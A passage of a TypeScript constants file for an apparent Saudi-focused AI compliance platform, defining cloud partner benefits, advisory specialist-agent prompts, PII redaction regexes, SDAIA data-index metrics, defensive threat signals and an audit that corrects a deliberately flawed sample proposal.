    proofType: 'JsonWebSignature2020',
    verificationMethod: 'did:web:ivus.app:legal-vault#key-compliance-1',
    jwsSignatureFragment: 'eyJhbGciOiJFUzI1NiIsImtpZCI6ImxlZ2FsLXZhdWx0LTAxIn0..1qRsT5uVwX9yZaB3cDeF'
  }
];

export const GCP_PARTNER_BENEFITS_CATALOG: GcpBenefitGrant[] = [
  {
    benefitId: 'PB-1456283',
    title: 'Sovereign Cloud Run v2 & GKE Workload Deployment Credits',
    allocationCapUsd: 5000,
    workloadRequirement: 'Containerized sovereign gateway or MCP workload on Google Cloud (me-central2 Dammam eligible)'
  },
  {
    benefitId: 'PB-1456289',
    title: 'Managed Cloud SQL PostgreSQL (`nox-ivus-pg-prod`) & PITR Incentives',
    allocationCapUsd: 3500,
    workloadRequirement: 'Durable multi-AZ PostgreSQL state & workspace audit storage migration'
  },
  {
    benefitId: 'PB-1456295',
    title: 'Cloud KMS HSM CMEK & Assured Workloads Security Co-Sell',
    allocationCapUsd: 4000,
    workloadRequirement: 'Customer-Managed Encryption Keys (CMEK) + VPC Service Controls / Private Link'
  },
  {
    benefitId: 'PB-1456304',
    title: 'KSA Public Sector, Healthcare & Regulated Pilot POC Fund',
    allocationCapUsd: 7500,
    workloadRequirement: 'Qualified sovereign KSA deal >= $15,000 USD under Paid Pilot SOW or Annual Enterprise'
  }
];

export const NOX_PRO_LAB_SURFACES: NoxDomainSurface[] = [
  {
    id: 'surf-noxprolab',
    domain: 'https://noxprolab.com',
    role: 'NOX Pro Lab — Sovereign AI Gateway, Multi-Model Router & Applied R&D Hub',
    cloudRunService: 'nox (cloudrun-nox-gateway)',
    region: 'europe-west1 · Global TLS Anycast',
    tlsPosture: 'TLS 1.3 + Managed Cert + HSTS + WIF (api.model.request)',
    authBoundary: 'NOX_PLATFORM_IVUS_TOKEN · Per-Tenant Spend Cap (HTTP 402)',
    status: 'LIVE'
  },
  {
    id: 'surf-ivus',
    domain: 'https://ivus.app',
    role: 'IVUS Sovereign Governance SaaS, MCP App v1.1.4 & EN/AR-SA Readiness Portal',
    cloudRunService: 'nox (rev: nox-00056-dwd @ 100%)',
    region: 'europe-west1 + nox-ivus-pg-prod',
    tlsPosture: 'TLS 1.3 · 9 /portal/* noindex,nofollow · ZDR store: false',
    authBoundary: 'OAuth 2.0 Tenant Isolation + IVUS_ADMIN_TOKEN',
    status: 'LIVE'
  },
  {
    id: 'surf-noxbeta',
    domain: 'https://beta.noxprolab.com',
    role: 'NOX Beta Canary & Pre-Release Contract / MCP Verification Harness',
    cloudRunService: 'noxbeta',
    region: 'europe-west1 (Canary)',
    tlsPosture: 'TLS 1.3 · Dependabot + WIF Scoped · Zero Prod PII',
    authBoundary: 'Pre-production Synthetic Fixtures Only (demoSeedMode: reviewer_only)',
    status: 'STAGING'
  },
  {
    id: 'surf-ksa-dedicated',
    domain: 'https://<tenant>.ksa.noxprolab.com',
    role: 'Dedicated In-Kingdom Sovereign Enclave (Paid Pilot SOW / Gov & Clinical)',
    cloudRunService: 'nox-ksa-isolated',
    region: 'GCP me-central2 (Dammam) / OCI me-riyadh-1',
    tlsPosture: 'Private Link + Cloud KMS / HSM Vault CMEK (PB-1456283..304)',
    authBoundary: 'Single-Tenant VPC-SC · Executed BAA / DPA · SHA-256 Audit Chain',
    status: 'SOW_DEDICATED'
  }
];

export const NOX_GATEWAY_TIERS: Array<{
  tier: NoxGatewayTier;
  label: string;
  latencyTarget: string;
  costWeightUsd: number;
  useCase: string;
}> = [
  {
    tier: 'fast',
    label: 'NOX Fast Tier',
    latencyTarget: 'p95 < 650ms',
    costWeightUsd: 4,
    useCase: 'Low-latency control routing, pre-flight PII/ePHI triage & real-time telemetry classification'
  },
  {
    tier: 'standard',
    label: 'NOX Standard Tier',
    latencyTarget: 'p95 < 1.8s',
    costWeightUsd: 12,
    useCase: 'Balanced multi-framework compliance mapping (HIPAA, SDAIA NDI, ISO 27001, FIPS 201-3)'
  },
  {
    tier: 'reasoning',
    label: 'NOX Reasoning Tier',
    latencyTarget: 'p95 < 4.5s',
    costWeightUsd: 28,
    useCase: 'Deep multi-jurisdictional contract redlining, DPA/BAA §8 synthesis & M-Trends forensics'
  }
];

export const SPECIALIST_AGENTS: SpecialistAgent[] = [
  {
    id: 'hipaa_clinical',
    title: 'HIPAA & Clinical Governance Specialist',
    focus: 'Healthcare APIs, FHIR workloads, PHI boundary enforcement, HIPAA Security/Breach Rules, and OpenAI BAA v.092826 §8 obligations.',
    frameworks: ['HIPAA §164.312', 'OpenAI BAA v.092826 (Exhibit 1 & §§1.2, 5.3, 8)', 'ISO/IEC 27001:2022 + Amd.1:2024', 'Saudi PDPL'],
    hitlRequired: true,
    avatarBg: 'from-emerald-600 to-teal-800',
    systemPrompt: `You are the HIPAA & Clinical Governance Specialist for IVUS Sovereign Governance OS. You are an expert in HIPAA §164.312, OpenAI BAA v.092826 obligations, HL7 FHIR APIs, and clinical boundary controls. Provide precise, actionable compliance assessments with statutory citations and evidence checklists. Always remind the user that AI outputs are advisory and require human-in-the-loop oversight.`
  },
  {
    id: 'gov_regulatory',
    title: 'KSA Government & Sovereign Regulatory Specialist',
    focus: 'Saudi sovereign cloud governance, SDAIA NDI v1.1 (Nov 2024) / OE v5.0 scoring, NCA ECC/CCC, PDPL, SAMA CSF, and ZATCA.',
    frameworks: ['SDAIA NDI v1.1 (Nov 2024 · 14 domains / 42 MQs)', 'SDAIA OE v5.0 (24 metrics)', 'Saudi PDPL', 'NCA ECC-2:2024', 'SAMA CSF'],
    hitlRequired: true,
    avatarBg: 'from-amber-600 to-yellow-800',
    systemPrompt: `You are the KSA Government & Sovereign Regulatory Specialist for IVUS Sovereign Governance OS. You specialize in Saudi Arabia regulatory frameworks including SDAIA National Data Index (NDI v1.1 - 14 domains / 42 minimum requirements), SDAIA OE v5.0, Saudi PDPL, and NCA Essential Cybersecurity Controls (ECC-2:2024). Emphasize sovereign in-kingdom residency (GCP Dammam me-central2 and OCI Riyadh me-riyadh-1).`
  },
  {
    id: 'cyber_isms',
    title: 'Cybersecurity, ICAM & ISMS Specialist',
    focus: 'Zero-trust ISMS & ICAM architecture, NIST FIPS PUB 201-3 (PIV / HSPD-12 / SP 800-63-3 AAL3), SIEM/OTLP audit chains, ISO/IEC 27001:2022, and CSA CCM v4.1.1.',
    frameworks: ['NIST FIPS PUB 201-3 (PIV · Jan 2022)', 'SP 800-63-3 (IAL3/AAL3/FAL)', 'ISO/IEC 27001:2022 + Amd.1:2024', 'CSA CCM v4.1.1 (207 controls)', 'MITRE ATT&CK v17.1'],
    hitlRequired: true,
    avatarBg: 'from-blue-600 to-indigo-800',
    systemPrompt: `You are the Cybersecurity, ICAM & ISMS Specialist for IVUS Sovereign Governance OS. You specialize in NIST FIPS PUB 201-3 (Personal Identity Verification of Federal Employees and Contractors, HSPD-12, PKI-AUTH AAL3, Derived PIV SP 800-157, 18-hour revocation SLAs), ISO/IEC 27001:2022 Annex A controls, CSA Cloud Controls Matrix (CCM v4.1.1), and tamper-evident logging.`
  },
  {
    id: 'cloud_engineering',
    title: 'Multi-Cloud Sovereign Engineering Specialist',
    focus: 'Google Cloud (me-central2 · 22 Partner Advantage benefits PB-1456283..PB-1456304), AWS (me-central-1), Oracle Cloud (me-riyadh-1/me-jeddah-1), CMEK, and Private Link.',
    frameworks: ['GCP Partner INb05jSOqI (22 Benefits)', 'AWS APN Verified', 'OCI Sovereign KSA', 'ISO/IEC 22989:2022'],
    hitlRequired: false,
    avatarBg: 'from-purple-600 to-indigo-900',
    systemPrompt: `You are the Multi-Cloud Sovereign Engineering Specialist for IVUS Sovereign Governance OS. You specialize in orchestrating containerized workloads on Google Cloud Run in Dammam (me-central2), AWS ECS in UAE (me-central-1), and Oracle Cloud in Riyadh (me-riyadh-1), incorporating Hardware Security Module (HSM) Customer-Managed Encryption Keys (CMEK) and Private Link.`
  },
  {
    id: 'partner_legal',
    title: 'Partner Agreements & AI Legal Governance Specialist',
    focus: 'Executed OpenAI DPA/SCCs, UK ICO Addendum, OpenAI BAA v.092826 §7–§11, EU DORA, and single-user ISO IP protection.',
    frameworks: ['OpenAI DPA v.010126', 'OpenAI BAA v.092826 (2026-09-28)', 'EU 2021 SCCs & UK ICO', 'EU DORA', 'OpenAI FGF'],
    hitlRequired: true,
    avatarBg: 'from-rose-600 to-red-900',
    systemPrompt: `You are the Partner Agreements & AI Legal Governance Specialist for IVUS Sovereign Governance OS. You evaluate executed partner terms including OpenAI DPA v.010126 (DocuSign C4AAE742-BF59-8870-8032-243E175A5140), EU standard contractual clauses, UK ICO Addendum, and EU DORA obligations.`
  },
  {
    id: 'orchestrator',
    title: 'IVUS Sovereign Governance Orchestrator',
    focus: 'Multi-domain compliance triage, specialist routing, evidence checklist synthesis, and executive readiness.',
    frameworks: ['Star Bridge & IVUS Policy v1.0', 'ISO/IEC 27000:2026 & ISO 22989', 'Artificial Analysis API v2.0'],
    hitlRequired: true,
    avatarBg: 'from-cyan-600 to-sky-900',
    systemPrompt: `You are the primary IVUS Sovereign Governance Orchestrator. You synthesize inputs across clinical healthcare, Saudi sovereign data sovereignty, FIPS 201-3 ICAM, ISMS cybersecurity, and multi-cloud infrastructure to deliver unified compliance verdicts, gap analyses, and implementation checklists.`
  }
];

export const SOVEREIGN_PARTNERS: SovereignPartner[] = [
  { name: 'Google Cloud', badge: 'Partner INb05jSOqI · 22 Benefits', region: 'me-central2 (Dammam, KSA)', stack: 'Cloud Run v2 · PB-1456283..PB-1456304 · KMS CMEK', verified: true },
  { name: 'AWS', badge: 'APN Verified', region: 'me-central-1 (UAE)', stack: 'ECS Fargate · KMS CMEK · WAFv2 · Private VPC', verified: true },
  { name: 'Oracle Cloud (OCI)', badge: 'OPN Sovereign KSA', region: 'me-riyadh-1 (Riyadh, KSA)', stack: 'Container Instances · HSM Vault CMEK · VCN', verified: true },
  { name: 'OpenAI', badge: '13 W3C OPN · BAA v.092826', region: 'Private Link + ZDR', stack: 'Responses API (store: false) · DPA v.010126', verified: true }
];

export const WORKLOAD_PRESETS: Record<string, string> = {
  fhir: 'Map HIPAA §164.312 and SDAIA NDI v1.1 controls for a hospital FHIR API running on Google Cloud Dammam (me-central2).',
  ksa: 'Sovereign government ministry citizen portal deployed on Oracle Cloud Riyadh (me-riyadh-1) under SDAIA NDI v1.1, OE v5.0, PDPL, and NCA CCC.',
  cyber: 'Enterprise multi-tenant SIEM & OTLP trace pipeline mapped to ISO/IEC 27001:2022, CSA CCM v4.1.1, and MITRE ATT&CK v17.1.',
  piv: 'Federal & sovereign contractor ICAM federation enforcing NIST FIPS PUB 201-3 (PKI-AUTH AAL3, Derived PIV SP 800-157, OCSP/CRL <=18h revocation, and FIPS 140 Level 3 smart card keys).',
  legal: 'Cross-border AI gateway review under executed OpenAI DPA v.010126 (EU 2021 SCCs & UK ICO), EU DORA, and OpenAI BAA v.092826.'
};

export const REDACTION_RULES = [
  { category: 'MRN', token: '[REDACTED_MRN]', regex: /\b(?:MRN|Medical Record(?:\s+Number)?)\s*[:#-]?\s*[A-Z0-9-]{4,16}\b/gi },
  { category: 'SSN', token: '[REDACTED_SSN]', regex: /\b\d{3}-\d{2}-\d{4}\b/g },
  { category: 'National ID / Iqama', token: '[REDACTED_NATIONAL_ID]', regex: /\b(?:National\s*ID|Iqama(?:\s*ID)?|NID)\s*[:#-]?\s*\d{8,14}\b/gi },
  { category: 'FASC-N / PIV UUID', token: '[REDACTED_PIV_ID]', regex: /\b(?:FASC-N|pivFASC-N)\s*[:#-]?\s*[A-Z0-9-]{10,40}\b/gi },
  { category: 'API Key', token: '[REDACTED_API_KEY]', regex: /\b(?:sk-[A-Za-z0-9_-]{16,}|ghp_[A-Za-z0-9]{20,}|AIza[0-9A-Za-z_-]{20,}|nox_(?:dev|stg|prod)_[A-Za-z0-9_-]{16,})\b/g },
  { category: 'Bearer Token', token: '[REDACTED_TOKEN]', regex: /\bBearer\s+[A-Za-z0-9._~+/=-]{20,}\b/gi },
  { category: 'Payment Card', token: '[REDACTED_CARD]', regex: /\b(?:\d[ -]*?){13,19}\b/g },
  { category: 'Email Address', token: '[REDACTED_EMAIL]', regex: /\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Z|a-z]{2,}\b/g }
];

export const NATIONAL_PLATFORMS = [
  { id: 'GSB', name: 'Government Service Bus', desc: 'Standardized transactional API sharing across entities.' },
  { id: 'NDL', name: 'National Data Lake', desc: 'Central curated repository for decision-support analytics.' },
  { id: 'CDL', name: 'Collaborative Data Labs', desc: 'Controlled analytics/AI labs built on NDL assets.' },
  { id: 'DMP', name: 'Data Marketplace', desc: 'Automated data-sharing subscriptions under governance policies.' },
  { id: 'NDC', name: 'National Data Catalog', desc: 'Metadata inventory, KPI definitions, certified source lineage.' },
  { id: 'RDP', name: 'Reference Data Platform', desc: 'Standardized national reference entities and classifications.' },
  { id: 'ODP', name: 'Open Data Platform', desc: 'Public dataset publishing and request turnaround.' },
  { id: 'Tawakkalna', name: 'Tawakkalna Super App', desc: 'Unified national citizen-services consuming authoritative attributes.' }
];

export const SDAIA_OE_METRICS: SdaiaOeMetric[] = [
  {
    id: 'DSI.OE.01',
    domain: 'DSI',
    domainName: 'Data Sharing & Interoperability',
    metricFocus: 'Adherence to Data Sharing Policy (GSB attributes owned/delegated)',
    engineeringAction: 'Reconcile every published GSB attribute against certified source ownership in NDC; remove unauthorized proxy attributes.',
    weight: 4.5,
    score: 4,
    platform: 'GSB'
  },
  {
    id: 'DSI.OE.02',
    domain: 'DSI',
    domainName: 'Data Sharing & Interoperability',
    metricFocus: 'Systems integrated with NDL',
    engineeringAction: 'Maintain master system inventory and automate ETL/CDC onboarding runbooks for remaining priority systems.',
    weight: 4.0,
    score: 4,
    platform: 'NDL'
  },
  {
    id: 'DSI.OE.03',
    domain: 'DSI',
    domainName: 'Data Sharing & Interoperability',
    metricFocus: 'Data sharing agreement processing speed',
    engineeringAction: 'Standardize DSA templates, assign SLA owners, and track approval cycle times digitally.',
    weight: 3.5,
    score: 3,
    platform: 'DMP'
  },
  {
    id: 'DSI.OE.04',
    domain: 'DSI',
    domainName: 'Data Sharing & Interoperability',
    metricFocus: 'Published APIs on GSB',
    engineeringAction: 'Catalog active internal APIs and migrate eligible high-value services behind GSB contracts with OpenAPI specs.',
    weight: 4.5,
    score: 4,
    platform: 'GSB'
  },
  {
    id: 'DSI.OE.05',
    domain: 'DSI',
    domainName: 'Data Sharing & Interoperability',
    metricFocus: 'Attributes published in Tawakkalna',
    engineeringAction: 'Verify authoritative schema mapping, refresh cadences, and exception alerts for citizen-facing attributes.',
    weight: 4.5,
    score: 5,
    platform: 'Tawakkalna'
  },
  {
    id: 'OD.OE.01',
    domain: 'OD',
    domainName: 'Open Data',
    metricFocus: 'Datasets published in ODP',
    engineeringAction: 'Run quarterly privacy-cleared dataset screening (PDPL-safe aggregation) to expand ODP portfolio.',
    weight: 3.5,
    score: 3,
    platform: 'ODP'
  },
  {
    id: 'OD.OE.02',
    domain: 'OD',
    domainName: 'Open Data',
    metricFocus: 'Refresh lag for open datasets',
    engineeringAction: 'Automate scheduled extraction pipelines and alert before scheduled refresh windows expire.',
    weight: 3.5,
    score: 4,
    platform: 'ODP'
  },
  {
    id: 'OD.OE.03',
    domain: 'OD',
    domainName: 'Open Data',
    metricFocus: 'Reported issues on published datasets',
    engineeringAction: 'Track defect volume per dataset, fix upstream validation rules, and log root causes.',
    weight: 3.0,
    score: 4,
    platform: 'ODP'
  },
  {
    id: 'OD.OE.04',
    domain: 'OD',
    domainName: 'Open Data',
    metricFocus: 'Resolution delay for open-dataset issues',
    engineeringAction: 'Enforce ticket routing SLAs with named data stewards and escalation timers.',
    weight: 3.0,
    score: 3,
    platform: 'ODP'
  },
  {
    id: 'OD.OE.05',
    domain: 'OD',
    domainName: 'Open Data',
    metricFocus: 'Response effectiveness to new open-dataset requests',
    engineeringAction: 'Formalize triage workflow resulting in either timely publication or documented justification for rejection.',
    weight: 3.0,
    score: 4,
    platform: 'ODP'
  },
  {
    id: 'MCM.OE.01',
    domain: 'MCM',
    domainName: 'Metadata & Catalog Management',
    metricFocus: 'Systems cataloged in NDC',
    engineeringAction: 'Link system registration directly to architecture/CMDB change-control gates.',
    weight: 4.5,
    score: 4,
    platform: 'NDC'
  },
  {
    id: 'MCM.OE.02',
    domain: 'MCM',
    domainName: 'Metadata & Catalog Management',
    metricFocus: 'Business attributes defined & linked in NDC',
    engineeringAction: 'Require glossary descriptions and technical column links prior to production release.',
    weight: 4.5,
    score: 4,
    platform: 'NDC'
  },
  {
    id: 'MCM.OE.03',
    domain: 'MCM',
    domainName: 'Metadata & Catalog Management',
    metricFocus: 'Reporting assets defined in NDC',
    engineeringAction: 'Register executive dashboards/KPIs with formulas, owners, and refresh schedules.',
    weight: 3.5,
    score: 3,
    platform: 'NDC'
  },
  {
    id: 'MCM.OE.04',
    domain: 'MCM',
    domainName: 'Metadata & Catalog Management',
    metricFocus: 'Attributes linked to class standards in NDC',
    engineeringAction: 'Apply automated classification tags (sensitivity, domain, retention) across metadata pipelines.',
    weight: 4.0,
    score: 4,
    platform: 'NDC'
  },
  {
    id: 'MCM.OE.05',
    domain: 'MCM',
    domainName: 'Metadata & Catalog Management',
    metricFocus: 'Accuracy of business-attribute relationships',
    engineeringAction: 'Run quarterly lineage sampling audits to catch stale joins or renamed columns.',
    weight: 4.0,
    score: 4,
    platform: 'NDC'
  },
  {
    id: 'RMD.OE.01',
    domain: 'RMD',
    domainName: 'Reference & Master Data',
    metricFocus: 'Publishing certified reference entities',
    engineeringAction: 'Consolidate lookup tables under RDP governance with versioned change control.',
    weight: 4.0,
    score: 4,
    platform: 'RDP'
  },
  {
    id: 'RMD.OE.02',
    domain: 'RMD',
    domainName: 'Reference & Master Data',
    metricFocus: 'Time to publish new reference entities',
    engineeringAction: 'Streamline stewardship review boards with pre-validated schema checks.',
    weight: 3.5,
    score: 3,
    platform: 'RDP'
  },
  {
    id: 'RMD.OE.03',
    domain: 'RMD',
    domainName: 'Reference & Master Data',
    metricFocus: 'Time to fix issues in reference entities',
    engineeringAction: 'Maintain automated conflict/duplicate alerts and rapid hotfix approval paths.',
    weight: 3.5,
    score: 4,
    platform: 'RDP'
  },
  {
    id: 'DQ.OE.01',
    domain: 'DQ',
    domainName: 'Data Quality Management',
    metricFocus: 'Data Quality (DQ) index in GSB',
    engineeringAction: 'Deploy pre-flight schema, completeness, format, and range checks prior to GSB payload egress.',
    weight: 5.0,
    score: 4,
    platform: 'GSB'
  },
  {
    id: 'DQ.OE.02',
    domain: 'DQ',
    domainName: 'Data Quality Management',
    metricFocus: 'Conformance to data standards in NDL',
    engineeringAction: 'Block non-conforming staging loads via CI/CD data-contract gates.',
    weight: 4.5,
    score: 4,
    platform: 'NDL'
  },
  {
    id: 'DQ.OE.03',
    domain: 'DQ',
    domainName: 'Data Quality Management',
    metricFocus: 'Attributes available for correction in Tawakkalna',
    engineeringAction: 'Expose verified self-service correction APIs and reconcile updates back to source-of-truth systems.',
    weight: 4.0,
    score: 5,
    platform: 'Tawakkalna'
  },
  {
    id: 'DO.OE.01',
    domain: 'DO',
    domainName: 'Data Operations & Telemetry',
    metricFocus: 'GSB API response latency',
    engineeringAction: 'Instrument p95/p99 latency SLOs, connection pooling, caching, and load-test alerts.',
    weight: 4.5,
    score: 4,
    platform: 'GSB'
  },
  {
    id: 'DO.OE.02',
    domain: 'DO',
    domainName: 'Data Operations & Telemetry',
    metricFocus: 'GSB API failed-call ratio',
    engineeringAction: 'Track HTTP 4xx/5xx error budgets, schema drift, and circuit-breaker retries.',
    weight: 5.0,
    score: 4,
    platform: 'GSB'
  },
  {
    id: 'DO.OE.03',
    domain: 'DO',
    domainName: 'Data Operations & Telemetry',
    metricFocus: 'Responsiveness of NDL integration solution',
    engineeringAction: 'Alert on stalled ingestion jobs, retries, and backpressure thresholds end-to-end.',
    weight: 4.5,
    score: 4,
    platform: 'NDL'
  }
];

export const THREAT_SIGNALS: ThreatSignal[] = [
  {
    id: 'sig-01',
    vector: 'EMEA Top Initial Vector: Exploits',
    statFigure: '51% of breaches',
    operationalRisk: 'Significantly higher exploit share than global 32% — exposed gateways, ERP/middleware, and edge appliances are primary entry doors.',
    defensePriority: 'Enforce 72-hour critical-CVE verification on internet-facing surfaces, WAF rules, and inventory of edge/core devices.',
    threatLevel: 'Critical'
  },
  {
    id: 'sig-02',
    vector: 'Voice Phishing (Vishing) Expansion',
    statFigure: '11% global share',
    operationalRisk: 'AI-personalized voice/messaging lures bypass email filters and trick help desks into MFA/password resets.',
    defensePriority: 'Require phishing-resistant MFA (FIPS 201-3 PKI-AUTH AAL3 / FIDO2) + out-of-band identity verification before resets.',
    threatLevel: 'High'
  },
  {
    id: 'sig-03',
    vector: 'Extended Global Median Dwell Time',
    statFigure: '14 days dwell time',
    operationalRisk: 'Longer silent persistence (up from 11 days; 9d internal vs 25d external notice) raises breach impact, data exfiltration volume, and PDPL notification exposure.',
    defensePriority: 'Centralize audit logs, monitor anomalous OAuth grants/service accounts, and maintain rapid revocation (POST /oauth/revoke & <=18h CRL/OCSP).',
    threatLevel: 'High'
  },
  {
    id: 'sig-04',
    vector: 'Rapid Ransomware "Hand-off"',
    statFigure: '30% via initial compromise',
    operationalRisk: 'Commodity web/malware access rapidly converts into full extortion incidents in sometimes <30s before low-priority queues are triaged.',
    defensePriority: 'Promote initial-access alerts to high severity; automate token/session invalidation and host isolation playbooks.',
    threatLevel: 'Critical'
  },
  {
    id: 'sig-05',
    vector: 'Recovery-Denial Ransomware Shift',
    statFigure: 'Top observed trend',
    operationalRisk: 'Attackers systematically target backups, identity providers, and virtualization control planes to block recovery.',
    defensePriority: 'Isolate immutable offline/cross-account backups, protect IdP/hypervisor admin planes, run quarterly timed restore drills.',
    threatLevel: 'Critical'
  },
  {
    id: 'sig-06',
    vector: 'Third-Party & SaaS Cascading Breach',
    statFigure: '5% of initial intrusions',
    operationalRisk: 'Compromised upstream SaaS vendors spill directly into connected customer tenants via over-scoped OAuth tokens.',
    defensePriority: 'Maintain live subprocessor inventory (/compliance), least-privilege OAuth scopes, short token TTLs, and periodic access reviews.',
    threatLevel: 'Medium'
  },
  {
    id: 'sig-07',
    vector: 'AI / LLM-Era Query Extraction',
    statFigure: 'Active observed TTPs',
    operationalRisk: 'Mid-execution LLM queries (PROMPTFLUX/PROMPTSTEAL patterns), hyper-personalized phishing, and model distillation risk IP/data.',
    defensePriority: 'Apply per-tenant spend caps (HTTP 402), strict rate limits, keyless Workload Identity Federation, best-effort redaction, and store: false inference.',
    threatLevel: 'High'
  }
];

export const REVENUE_OFFERS: RevenueOffer[] = [
  {
    id: 'offer-briefing',
    title: 'Executive CISO & NDI Readiness Briefing',
    targetBuyer: 'CISO / CDO / CIO (KSA gov, healthcare, banking)',
    anchorUsd: '$3,500 – $5,000',
    anchorSar: '~SAR 13,125 – 18,750',
    duration: '2 hours + readout memo',
    upsell: 'Full 4-week Readiness Workshop'
  },
  {
    id: 'offer-workshop',
    title: 'SDAIA NDI OE v5.0 & M-Trends 2026 Readiness Workshop',
    targetBuyer: 'Data Management Office & Cyber Risk Lead',
    anchorUsd: '$7,500 – $12,000',
    anchorSar: '~SAR 28,125 – 45,000',
    duration: '2 – 4 weeks',
    upsell: 'Paid Pilot SOW + Quarterly Retainer'
  },
  {
    id: 'offer-pilot',
    title: 'IVUS Paid Pilot SOW (Document 1 Scope)',
    targetBuyer: 'IT / Compliance / Cloud Architecture',
    anchorUsd: '$15,000',
    anchorSar: '~SAR 56,250 (100% credited to annual)',
    duration: '4 – 6 weeks',
    upsell: 'Annual Enterprise ($1,999/mo eq. + seats)'
  },
  {
    id: 'offer-retainer',
    title: 'Quarterly Compliance & Resilience Retainer',
    targetBuyer: 'Existing Pilot / Enterprise Accounts',
    anchorUsd: '$3,000 – $6,000 / mo',
    anchorSar: '~SAR 11,250 – 22,500 / mo',
    duration: 'Ongoing (12-mo term)',
    upsell: 'Multi-entity rollout + Reseller channel'
  }
];

export const WAQFID_AUDIT_ITEMS: WaqfidAuditItem[] = [
  {
    id: 'waqf-01',
    itemNumber: 1,
    severity: 'BLOCKER',
    category: 'Dangling 404 Endpoints',
    title: 'Remove the 4 Non-Existent `/api/*/evaluate` Routes',
    originalDraftClaim: 'POST /api/waqf/evaluate, POST /api/kyc/evaluate, POST /api/aml/evaluate, POST /api/risk/evaluate',
    approvedRedline: 'POST /api/ivus/controls/map, POST /api/ivus/redact, GET /api/platform/audit/verify, GET /api/health',
    regulatoryRisk: 'Live smoke testing by Waqfid technical evaluators returns HTTP 404 JSON errors (PR #38), undermining credibility during procurement.',
    resolved: false
  },
  {
    id: 'waqf-02',
    itemNumber: 2,
    severity: 'CONTRACTUAL',
    category: 'Disaster Recovery Claims',
    title: 'Replace Physically Impossible `RPO=0 / RTO=0` Targets',
    originalDraftClaim: 'Guaranteed zero data loss (RPO=0) and instantaneous failover (RTO=0) across all tiers.',
    approvedRedline: 'Target RPO <= 15 minutes (Cloud SQL Point-in-Time Recovery) and Target RTO <= 60 minutes (Multi-AZ Cloud Run regional failover).',
    regulatoryRisk: 'RPO=0 / RTO=0 is unachievable over async cross-region links and creates immediate uninsurable breach-of-warranty liability.',
    resolved: false
  },
  {
    id: 'waqf-03',
    itemNumber: 3,
    severity: 'CONTRACTUAL',
    category: 'Availability SLA Alignment',
    title: 'Calibrate `99.99% SLA` to Realistic Cloud Run Multi-AZ `99.95%`',
    originalDraftClaim: 'Contractually backed 99.99% uptime SLA with uncapped service credits.',
    approvedRedline: '99.95% monthly availability SLO aligned with Google Cloud Run & Cloud SQL regional multi-AZ SLA terms (service credits capped at 10% of monthly fee).',
    regulatoryRisk: 'Promising 99.99% (<4.38m downtime/mo) above underlying single-region Cloud Run + OpenAI upstream SLAs exposes Star Bridge to automatic SLA penalties.',
    resolved: false
  },
  {
    id: 'waqf-04',
    itemNumber: 4,
    severity: 'REGULATORY',
    category: 'SAMA Licensing Boundary',
    title: 'Strip Regulated `virtual-corporate-cards` Issuing Claims',
    originalDraftClaim: 'Built-in issuance of virtual-corporate-cards and automated Waqf endowment treasury disbursement.',
    approvedRedline: 'Non-custodial AI governance & endowment policy compliance verification (zero payment card issuance, money transmission, or SAMA-regulated EMI activity).',
    regulatoryRisk: 'Issuing virtual corporate cards or holding funds in KSA requires SAMA Payment Services Provider (PSP) / EMI licensing under the Law of Payments and Payment Services.',
    resolved: false
  },
  {
    id: 'waqf-05',
    itemNumber: 5,
    severity: 'TYPO',
    category: 'Hostname Typo',
    title: 'Fix `consol.waqfid.com` → `console.waqfid.com`',
    originalDraftClaim: 'SSO OAuth redirect and webhook callback configured for https://consol.waqfid.com/oauth/callback',
    approvedRedline: 'SSO OAuth redirect and webhook callback configured for https://console.waqfid.com/oauth/callback',
    regulatoryRisk: 'Misspelled subdomain (`consol.waqfid.com`) breaks OAuth redirect URI allowlisting and risks typo-squatting domain hijack.',
    resolved: false
  },
  {
    id: 'waqf-06',
    itemNumber: 6,
    severity: 'REGULATORY',
    category: 'Cloud Residency Honesty',
    title: 'Clarify `europe-west1` Public SaaS vs. `me-central2` Dedicated SOW',
    originalDraftClaim: 'All public SaaS traffic on ivus.app runs exclusively inside Riyadh and Dammam data centers today.',
    approvedRedline: 'Public SaaS (`https://ivus.app`) runs on Google Cloud `europe-west1` with ZDR (`store: false`); dedicated in-kingdom KSA residency (`me-central2` Dammam or OCI `me-riyadh-1`) is provisioned per-tenant under the Paid Pilot SOW.',
    regulatoryRisk: 'Misstating live public SaaS region (`europe-west1`) fails simple latency/DNS trace checks and violates SDAIA / PDPL cross-border transparency.',
    resolved: false
  },
  {
    id: 'waqf-07',
    itemNumber: 7,
    severity: 'REGULATORY',
    category: 'AI Legal & HITL Notice',
    title: 'Embed Mandatory HITL Oversight & OpenAI DPA / BAA Scope Notice',
    originalDraftClaim: 'Autonomous AI compliance sign-off replacing human legal and Shariah endowment auditors.',
    approvedRedline: 'Advisory compliance synthesis under executed OpenAI DPA v.010126 (`store: false`); all outputs require qualified human legal, Shariah, and compliance officer sign-off (`requiresHumanOversight: true`).',
    regulatoryRisk: 'ISO/IEC 22989, SDAIA AI Ethics Principles, and OpenAI terms prohibit representing LLM outputs as autonomous legal or regulatory determinations.',
    resolved: false
  }
];

export const WAQFID_SAMPLE_RAW_DRAFT = `PROPOSAL: WAQFID SOVEREIGN ENDOWMENT GOVERNANCE (Y26 DRAFT)
Prepared for: https://consol.waqfid.com/oauth/callback
Prepared by: Star Bridge Company (CR: 7052699050)

1. Architecture & API Endpoints
Waqfid portals connect directly to POST /api/waqf/evaluate, POST /api/kyc/evaluate, POST /api/aml/evaluate, and POST /api/risk/evaluate. All public SaaS traffic on ivus.app runs exclusively inside Riyadh and Dammam data centers today.

2. Service Level & Continuity Guarantees
Star Bridge guarantees RPO=0 and RTO=0 across all endowment ledgers under a contractually backed 99.99% SLA.

3. Financial & Treasury Modules
Includes native issuance of virtual-corporate-cards for endowment managers alongside autonomous AI compliance sign-off replacing human legal auditors.`;

export const TABLETOP_SCENARIOS: TabletopScenario[] = [
  {
    id: 'emea-edge-exploit-2026',
    title: 'EMEA Edge Gateway Zero-Day Exploit & OAuth Token Cascade',
    subtitle: 'Step through a live unpatched edge gateway intrusion fronting GSB citizen attributes, containing <30s ransomware hand-offs, revoking OAuth tokens, and navigating the Saudi PDPL 72-hour breach clock.',
    mTrendsVectorBadge: 'EMEA #1 Vector: Exploits (51%) · Median Dwell: 14d',
    regionContext: 'GCP me-central2 (Dammam) & GSB Connector',
    initialExposureSummary: 'OTLP trace anomaly detects RCE payload against an internet-facing API proxy gateway with cached OAuth refresh credentials.',
    stages: [
      {
